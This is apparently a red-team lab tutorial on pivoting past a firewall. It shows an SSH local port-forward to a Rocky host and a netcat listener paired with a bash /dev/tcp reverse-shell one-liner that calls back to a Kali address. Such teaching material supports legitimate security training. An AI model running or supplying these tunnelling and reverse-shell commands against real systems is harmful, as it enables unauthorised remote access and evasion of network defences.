The service is bound to an interface you cannot communicate with (like 127.0.0.1)   
The service is inaccessible due to firewalls (firewalld) or other filtering devices (a vyos or pfsense  
  firewall).  It is possible that you have access to another target that can access the intended victim.   
You just don't happen to have access to msfconsole or some of the kali built in tunneling and proxy tools.  
   
Our job now is to get around that pesky firewalld running on Rocky.  We will create a tunnel through our ssh session such that we can bind to a local port on kali, have the communications traverse the ssh tunnel and be redirected to the port of our choice on the other end.  The other end of the tunnel can be a local address as in this example or could be another IP address and port altogether.  This is known as pivoting in Red team parlance.   
    
First for the forward tunnel create a web page via python for the tunnel to pull from:   
* **python3 -m http.server 8222**   
   
Then
**ssh -N -L 0.0.0.0:9111:10.0.17.200:8222 robert.segee@cyber@10.0.17.200**   
   
Now you should be able to curl the webpage   

***

Let's say you don't have direct ssh access to the target but rather you have an interactive console like a reverse shell that you acquired during the process of landing a foothold on the target.  Maybe the target doesn't have ssh services running at all.  We can still use the ssh client on the target to create a tunneling condition with the target.  In this case Kali would be the ssh server.  Great care needs to be taken so that your target doesn't actually reach over and exploit you.   
   
On one terminal listen for port **nc -nvlp 8224**   
   
On the second terminal make sure the python3 server is still running   
   
On the third terminal which is logged into the rocky box, run the command   
* **bash -i >&/dev/tcp/10.0.17.66/8224 0>&1**   
Now you should have a reverse shell open into rocky on the listener terminal   

***


